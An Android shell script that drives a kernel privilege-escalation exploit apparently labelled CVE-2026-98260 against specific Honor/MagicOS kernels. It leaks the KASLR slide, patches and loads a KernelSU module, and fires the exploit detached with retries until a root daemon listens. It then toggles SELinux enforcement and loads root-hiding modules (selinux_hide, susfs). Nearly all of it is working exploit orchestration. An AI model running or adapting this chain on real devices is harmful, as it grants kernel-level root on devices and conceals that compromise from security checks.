#!/system/bin/sh
# CVE-2026-98260 (B2) + ko-dynpatch dynamic LKM route.
#   preflight -> slide (exploit --check) -> kopatch manager LKM ->
#   detached fire (B2) -> rootd -> su98260 direct-exec dynload (main KO +
#   ksuhook + ksud) -> su check -> crown manager -> selinux_hide -> susfs
set -u
SELF_DIR=${0%/*}
. "${COMMON_SH:-$SELF_DIR/common.sh}"

EXP=${EXP:-}
DYNLOAD=${DYNLOAD:-$BIN/dynload}
SUCLIENT=${SUCLIENT:-$BIN/su98260}
SUCALL=${SUCALL:-$BIN/sucall}
KOPATCH=${KOPATCH:-$BIN/kopatch}
KO_IN=${KO_IN:-$MGR/manager.ko}
KSUD=${KSUD:-$MGR/ksud}
_SYMS_REL=${RELEASE:-$(meta_val RELEASE)}
SYMS=${SYMS:-$BUNDLE/syms/$_SYMS_REL.txt}
KO2=${KO2:-$BIN/ksuhook.ko}
KSUSELHIDE=${KSUSELHIDE:-$BIN/ksuselhide.ko}
RELEASE=${RELEASE:-$(meta_val RELEASE)}
if [ -z "$EXP" ]; then
  case "$RELEASE" in
    *-g7db56fb8f741) EXP=$BIN/exploit-98260-g7db ;;
    *) EXP=$BIN/exploit-98260 ;;
  esac
fi
PKG=${PKG:-$(meta_val PKG)}
FLAVOR=${FLAVOR:-$(meta_val FLAVOR)}
CERT_SIZE=${CERT_SIZE:-$(meta_val CERT_SIZE)}
CERT_SHA256=${CERT_SHA256:-$(meta_val CERT_SHA256)}
MANAGER_AUTH=${MANAGER_AUTH:-$(meta_val MANAGER_AUTH)}
MANAGER_AUTH=${MANAGER_AUTH:-auto}
MODARGS=${MODARGS:-allow_shell=1}

UPTIME_MIN=${UPTIME_MIN:-90}
WAIT_S=${WAIT_S:-120}
CLEAN_RETRIES=${CLEAN_RETRIES:-2}
LOCKERS=${LOCKERS:-7}
MAX_ATTEMPTS=${MAX_ATTEMPTS:-4}
CHURN_ROUNDS=${CHURN_ROUNDS:-4}
CHURN_PER_CPU=${CHURN_PER_CPU:-512}
UID_TRIES=${UID_TRIES:-6}
SELINUX_TRIES=${SELINUX_TRIES:-8}
SIG_TRIES=${SIG_TRIES:-8}
WAIT_CAP_S=${WAIT_CAP_S:-12}
BUDGET_S=${BUDGET_S:-600}
DYN_SELHIDE=${DYN_SELHIDE:-1}
DYN_SU_CHECK=${DYN_SU_CHECK:-1}
DYN_CROWN_MANAGER=${DYN_CROWN_MANAGER:-1}
DYN_SUSFS=${DYN_SUSFS:-0}
SLIDE=${SLIDE:-}

# ---- 0) preflight -----------------------------------------------------
step preflight "环境检查"
rel=$(uname -r)
[ -n "$RELEASE" ] || fail meta_no_release "" 2
[ "$rel" = "$RELEASE" ] || fail bad_kernel "got=$rel want=$RELEASE" 2
case "$RELEASE" in
  *-geea2a15bc40e) fail kernel_fixed "CVE-2026-98260 在 MagicOS 11.0.0.125 已修复，禁止开火" 2 ;;
esac
for f in "$EXP" "$DYNLOAD" "$SUCLIENT" "$SUCALL" "$KOPATCH" "$KO_IN" "$SYMS" "$KO2" "$KSUD"; do
  need_file "$f"
done
chmodx "$EXP" "$DYNLOAD" "$SUCLIENT" "$SUCALL" "$KOPATCH" "$KSUD"
check_modargs "$MODARGS" "$KO_IN"
up=$(uptime_s)
[ "$up" -ge "$UPTIME_MIN" ] || fail "uptime_${up}s" "need ${UPTIME_MIN}s" 2
mod_live kernelsu && fail ksu_already_live "need a clean boot" 2
check_armed
rm -f /data/local/tmp/pc98260-root.sock 2>/dev/null
ok preflight "release=$rel uptime=${up}s pkg=$PKG"

# ---- 1) slide ----------------------------------------------------------
step slide "获取 KASLR slide"
if [ -z "$SLIDE" ]; then
  timeout 25 "$EXP" --check >"$WORK/check.json" 2>&1
  ck=$?
  SLIDE=$(sed -n 's/.*"slide"[[:space:]]*:[[:space:]]*"\(0x[0-9a-fA-F]*\)".*/\1/p' "$WORK/check.json" | tail -1)
  log "check_rc=$ck $(tail -1 "$WORK/check.json")"
fi
[ -n "$SLIDE" ] || fail no_slide "$(tail -1 "$WORK/check.json" 2>/dev/null)" 3
check_slide_align "$SLIDE" || fail slide_unaligned "$SLIDE" 3
ok slide "$SLIDE"

# ---- 2) kopatch manager LKM before firing -----------------------------
KO_OUT="$WORK/ko.patched.ko"
LMODE=${EXTRACTKIT_LOADER:-kopatch}
if [ "$LMODE" = "kopatch" ]; then
  step kopatch "修补管理器 LKM"
  KO_OUT="$WORK/ko.patched.ko"
  rm -f "$KO_OUT"
  "$KOPATCH" "$KO_IN" "$KO_OUT" "$SYMS" "$SLIDE" "$RELEASE" \
    --no-verify --no-track --flavor "$FLAVOR" >"$WORK/kopatch.txt" 2>&1
  kp=$?
  log "kopatch_rc=$kp $(grep -E 'PATCHED=' "$WORK/kopatch.txt" | tail -1)"
  grep -qE 'PATCHED=[0-9]+ MISSING=0' "$WORK/kopatch.txt" || {
    cat "$WORK/kopatch.txt" >>"$LOG" 2>/dev/null; fail ko_patch_miss "rc=$kp" 4; }
  ok kopatch "$(grep -E 'PATCHED=' "$WORK/kopatch.txt" | tail -1)"
else
  log "loader=lateload: skip kopatch, use ksud late-load via ek_finalize.sh"
fi

# ---- 3) ksu.param ------------------------------------------------------
printf '%s' "$MODARGS" >"$WORK/ksu.param"
chmod 644 "$WORK/ksu.param"

# ---- 4) fire loop (auto-retry only on provably untouched kernel) ------
step fire "开火（detached）"
attempt=0
ROOTD_OK=0
ACTIVE_FL=""
while [ "$attempt" -le "$CLEAN_RETRIES" ] && [ "$ROOTD_OK" = 0 ]; do
  attempt=$((attempt+1))
  FL="$WORK/fire.log"
  [ "$attempt" -gt 1 ] && FL="$WORK/fire.log.$attempt"
  rm -f "$FL"
  mark_armed
  cat >"$WORK/fire.exp.sh" <<EOF
#!/system/bin/sh
cd "$WORK" || exit 1
PC98260_SLIDE="$SLIDE" PC98260_KSU_SIG=1 PC98260_LOCKERS=$LOCKERS \
PC98260_PRESSURE_KB=auto PC98260_MAX_ATTEMPTS=$MAX_ATTEMPTS \
PC98260_CHURN_PER_CPU=$CHURN_PER_CPU PC98260_CHURN_ROUNDS=$CHURN_ROUNDS \
PC98260_WAIT_CAP_S=$WAIT_CAP_S PC98260_BUDGET_S=$BUDGET_S PC98260_B2=1 \
PC98260_UID_TRIES=$UID_TRIES PC98260_SELINUX_TRIES=$SELINUX_TRIES \
PC98260_SIG_TRIES=$SIG_TRIES \
  "$EXP" --no-real-cred >"$FL" 2>&1
EOF
  chmodx "$WORK/fire.exp.sh"
  if command -v setsid >/dev/null 2>&1; then
    setsid sh "$WORK/fire.exp.sh" </dev/null >/dev/null 2>&1 &
  else
    ( trap '' HUP; sh "$WORK/fire.exp.sh" </dev/null >/dev/null 2>&1 & )
  fi
  log "fired attempt=$attempt (detached)"
  ticks=$((WAIT_S * 4)); i=0; outcome=""
  while [ "$i" -lt "$ticks" ]; do
    sleep 0.25; i=$((i+1))
    if grep -q '\[rootd\] listening at' "$FL" 2>/dev/null; then outcome=rootd; break; fi
    [ $((i % 4)) -eq 0 ] || continue
    if grep -q '98260_ABORT=' "$FL" 2>/dev/null; then outcome=aborted; break; fi
    if grep -qE 'underaligned|Aborted' "$FL" 2>/dev/null; then outcome=fatalbin; break; fi
    if grep -q 'clean exit (retry safe)' "$FL" 2>/dev/null; then outcome=clean; break; fi
    if ! pidof exploit-98260 >/dev/null 2>&1; then
      sleep 1
      if grep -q '\[rootd\] listening at' "$FL" 2>/dev/null; then outcome=rootd; break; fi
      if grep -qE 'installed at|writes=80 hit=1|page_freed=1|zeroing selinux_state' "$FL" 2>/dev/null; then
        outcome=touched_fail; break
      fi
      outcome=clean; break
    fi
  done
  [ -n "$outcome" ] || outcome=timeout
  waited_s=$(( (i + 3) / 4 ))
  log "fire attempt=$attempt outcome=$outcome waited=${waited_s}s"
  tail -25 "$FL" >>"$LOG" 2>/dev/null
  if [ "$outcome" = rootd ]; then
    ROOTD_OK=1; ACTIVE_FL="$FL"
  elif [ "$outcome" = aborted ] || [ "$outcome" = fatalbin ]; then
    fail "$outcome" "see fire.log" 5
  elif [ "$outcome" = touched_fail ] || [ "$outcome" = timeout ]; then
    fail "$outcome" "kernel touched or still alive; no auto-retry" 5
  elif [ "$outcome" = clean ]; then
    if [ "$attempt" -gt "$CLEAN_RETRIES" ]; then fail clean_retries_exhausted "" 5; fi
    log "clean failure -> auto retry $attempt/$CLEAN_RETRIES"
    sleep 1
  fi
done
[ "$ROOTD_OK" = 1 ] || fail no_rootd "" 5
[ -n "$ACTIVE_FL" ] || ACTIVE_FL="$WORK/fire.log"
grep -q '\[child-cred\] k: uid=0 euid=0' "$ACTIVE_FL" 2>/dev/null \
  || warn rootd_child_uid_not_zero "$(grep '\[child-cred\] k:' "$ACTIVE_FL" 2>/dev/null | tail -1)"
ok rootd "rootd listening (attempt=$attempt)"

# ---- 5) loader: kopatch native dynload OR ksud late-load via ek_finalize ---
if [ "$LMODE" = "lateload" ]; then
  step finalize "ksud late-load + 注册管理器"
  RFIN="$WORK/rootfin.sh"
  {
    echo "#!/system/bin/sh"
    echo "export EXTRACTKIT_LOADER=lateload"
    echo "export EXTRACTKIT_STAGE=/data/local/tmp/extract-kit/ksu_stage.sh"
    echo "export EXTRACTKIT_FIN_DIR=/data/local/tmp/extractkit-fin"
    echo "export EXTRACTKIT_MGR=$PKG"
    echo "export EXTRACTKIT_KSUD_PATH=$KSUD"
    echo "exec sh /data/local/tmp/extract-kit/ek_finalize.sh"
  } >"$RFIN"
  chmodx "$RFIN"
  timeout 300 "$SUCLIENT" -c "sh $RFIN" >"$WORK/finalize.txt" 2>&1
  frc=$?
  cat "$WORK/finalize.txt"
  cat "$WORK/finalize.txt" >>"$LOG" 2>/dev/null
  # 成功判据只看 /proc/modules：finalize 字符串/退出码只作诊断。
  if ! mod_live kernelsu; then fail no_kernelsu_module "after finalize" 6; fi
  ok finalize "lateload registered"
else
  # ---- 5) dynamic KO load through rootd direct-exec ---------------------
  step dynload "加载主 KO + ksuhook"
  DL_OUT="$WORK/dynload.log"
  timeout 25 "$SUCLIENT" -c "!$DYNLOAD $KO_OUT $KO2 $KSUD $WORK/ksu.param" >"$DL_OUT" 2>&1
  dlrc=$?
  log "dynload_rc=$dlrc $(grep -E 'DYNLOAD=|finit_module|label rc|enforce ' "$DL_OUT" | tr '\n' ' ')"
  cat "$DL_OUT" >>"$LOG" 2>/dev/null
  if ! grep -q 'DYNLOAD=ok' "$DL_OUT" 2>/dev/null && [ "$dlrc" -ne 0 ]; then
    if mod_live kernelsu; then
      log "retry dynload (main live, repairing companion)"
      timeout 25 "$SUCLIENT" -c "!$DYNLOAD $KO_OUT $KO2 $KSUD $WORK/ksu.param" >>"$DL_OUT" 2>&1
      dlrc=$?
      log "dynload_rc2=$dlrc $(grep -E 'DYNLOAD=' "$DL_OUT" | tail -1)"
    fi
  fi
  if mod_live kernelsu; then log "dynload module already live; DYNLOAD 字符串只作诊断 rc=$dlrc"; else
    grep -q 'DYNLOAD=ok' "$DL_OUT" 2>/dev/null || fail dynload_failed "rc=$dlrc" 6
    fail no_kernelsu_module "" 6
  fi
  log "modules: $(grep -E '^(kernelsu|ksuhook) ' /proc/modules | tr '\n' ';') enforce=$(getenforce 2>/dev/null)"
  ok dynload "kernelsu=$(mod_count kernelsu) ksuhook=$(mod_count ksuhook)"
fi

# ---- 6) verify su ------------------------------------------------------
maybe_sucheck

# ---- 6b) hme_fix panic guard (Honor hyperhold) -------------------------
maybe_hme_fix

# ---- 7) enforce restore -------------------------------------------------
enf=$(getenforce 2>/dev/null)
if [ "$enf" != "Enforcing" ]; then
  "$SUCALL" 'echo 1 > /sys/fs/selinux/enforce' >"$WORK/enforce.txt" 2>&1 || true
  sleep 0.2
  log "enforce_restore=$(getenforce 2>/dev/null)"
fi

# ---- 8) crown manager --------------------------------------------------
if [ "$LMODE" = "kopatch" ]; then maybe_crown; else log "crown skipped: registered by ek_finalize"; fi

# ---- 9) optional selinux_hide ------------------------------------------
maybe_selhide

# ---- 10) optional FinaSU feature repair --------------------------------
maybe_ksufeature

# ---- 10b) optional ksuhook probe_mode ----------------------------------
maybe_ksuhook_mode

# ---- 11) optional SUSFS guard LKM --------------------------------------
maybe_susfs

final_report
